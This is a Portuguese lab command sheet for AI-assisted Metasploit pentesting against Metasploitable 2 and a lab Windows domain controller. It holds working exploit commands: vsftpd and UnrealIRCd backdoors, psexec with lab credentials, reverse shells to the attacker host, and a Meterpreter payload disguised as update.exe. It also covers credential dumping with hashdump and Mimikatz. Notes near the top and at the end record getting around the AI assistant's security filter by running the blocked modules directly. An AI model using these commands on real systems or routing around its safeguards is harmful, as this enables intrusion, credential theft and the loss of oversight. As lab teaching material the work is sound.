# Roteiro de Comandos — Pentest Assistido por IA com Metasploit
**Disciplina:** M2 – D2 – Exploração de Sistemas e Privilege Escalation
**Alvos:** Metasploitable 2 (192.168.1.8) · Controlador de Domínio Windows (192.168.1.25, DC01 / invoke.local)
**Atacante:** Kali Linux (192.168.1.3)

> Ambiente isolado de laboratório. As credenciais abaixo são as do lab.

---

## 0. Preparação do ambiente (na Kali)

```bash
# Banco e serviço do Metasploit
sudo systemctl start postgresql
sudo msfdb init

# Subir o RPC do Metasploit (ponte usada pelo MCP) — mesma senha no MCP
msfrpcd -P Ignite@987 -S -a 127.0.0.1 -p 55553

# Instalar o servidor MCP do Metasploit (Kali já empacota)
sudo apt install metasploitmcp
```

**Conectar a IA (Claude Code) ao Metasploit via MCP:**
```bash
claude mcp add metasploit -s user -e MSF_PASSWORD=Ignite@987 -- metasploitmcp --transport stdio
claude mcp list        # tem que mostrar: metasploit  ✓ Connected
```
> Dentro do Claude Code, as ordens são em linguagem natural (ex.: `scan 192.168.1.8`), com aprovação manual a cada ação. Quando o filtro de segurança bloquear, roda-se o mesmo módulo direto no `msfconsole`.

---

## Cenário 1 — Alvo Linux (Metasploitable 2 — 192.168.1.8)

**Reconhecimento:**
```bash
nmap -sV -T4 -Pn --top-ports 1000 192.168.1.8
```

**Exploração do backdoor vsftpd 2.3.4 (CVE-2011-2523) → root:**
```
msfconsole -q
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.1.8
run
sessions -l
```

**Enumeração de compartilhamentos SMB (via sessão):**
```
use auxiliary/scanner/smb/smb_enumshares
set RHOSTS 192.168.1.8
run
```

**Segunda falha — UnrealIRCd 3.2.8.1 (CVE-2010-2075), porta 6667:**
```
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RHOSTS 192.168.1.8
set PAYLOAD cmd/unix/reverse_perl
set LHOST 192.168.1.3
run
```

---

## Cenário 2 — Controlador de Domínio Windows (192.168.1.25)

**Reconhecimento:**
```bash
nmap -sV -Pn 192.168.1.25
```

**Validar credenciais antes de explorar (evita lockout):**
```bash
nxc smb 192.168.1.25 -u Administrator -p 'Invoke@2026!'
# Procure o [+]  (e, se aparecer, o (Pwn3d!))
```

**Exploração via psexec → sessão SYSTEM:**
```bash
msfconsole -q -x 'use exploit/windows/smb/psexec; set RHOSTS 192.168.1.25; set SMBUser Administrator; set SMBPass Invoke@2026!; set SMBDomain invoke.local; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST 192.168.1.3; set LPORT 4444; exploit'
```

**Confirmar acesso (dentro do meterpreter):**
```
getuid
sysinfo
```

**Pós-exploração — módulos e compartilhamentos:**
```
# Listar módulos de pós-exploração do Windows
search post/windows/gather

# Enumerar shares do DC (sobre a sessão aberta)
use post/windows/gather/enum_shares
set SESSION 1
run
```

---

## Cenário 3 — Geração e entrega de payload

**Terminal 1 — gerar o payload:**
```bash
mkdir -p /root/payloads
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.3 LPORT=443 -f exe -o /root/payloads/update.exe
ls -la /root/payloads
```

**Terminal 2 — handler (fica escutando o payload):**
```bash
msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST 192.168.1.3; set LPORT 443; exploit -j'
```

**Terminal 3 — acessar o DC e entregar o payload (porta 4444 pra não bater com a 443):**
```bash
msfconsole -q -x 'use exploit/windows/smb/psexec; set RHOSTS 192.168.1.25; set SMBUser Administrator; set SMBPass Invoke@2026!; set SMBDomain invoke.local; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST 192.168.1.3; set LPORT 4444; exploit'
```
Já no `meterpreter >`:
```
upload /root/payloads/update.exe C:\\Windows\\Temp\\update.exe
execute -f "C:\\Windows\\Temp\\update.exe"
```

**Confirmar a sessão do payload (no handler do Terminal 2):**
```
sessions -l
sessions -i <id>
getuid
sysinfo
```

**Evidência do payload no alvo:**
```
getpid
ls C:\\Windows\\Temp        # mostra o update.exe
ps                          # procurar update.exe rodando como SYSTEM
pwd
```

---

## Comandos extras úteis (pós-exploração)

```
# Gestão de sessões
sessions -l                 # listar sessões
sessions -i <id>            # interagir
background                  # sair da sessão sem fechar
sessions -C <comando>       # rodar um comando meterpreter em todas as sessões

# Dentro do meterpreter
getuid                      # usuário atual
getprivs                    # privilégios do token
sysinfo                     # dados do host
hashdump                    # hashes de senha locais (SAM)
shell                       # cair no cmd do Windows
upload <local> <remoto>     # enviar arquivo
download <remoto> <local>   # baixar arquivo

# Mimikatz (coleta de credenciais)
load kiwi
creds_all

# Sair do msfconsole
exit -y
```

> **Observação registrada no relatório:** nas ações contra o Controlador de Domínio, o filtro de segurança do assistente de IA (API Error [cyber]) interrompeu a execução. A etapa foi concluída rodando os mesmos módulos direto no `msfconsole`, com resultado idêntico — um limite prático do pentest assistido por IA.
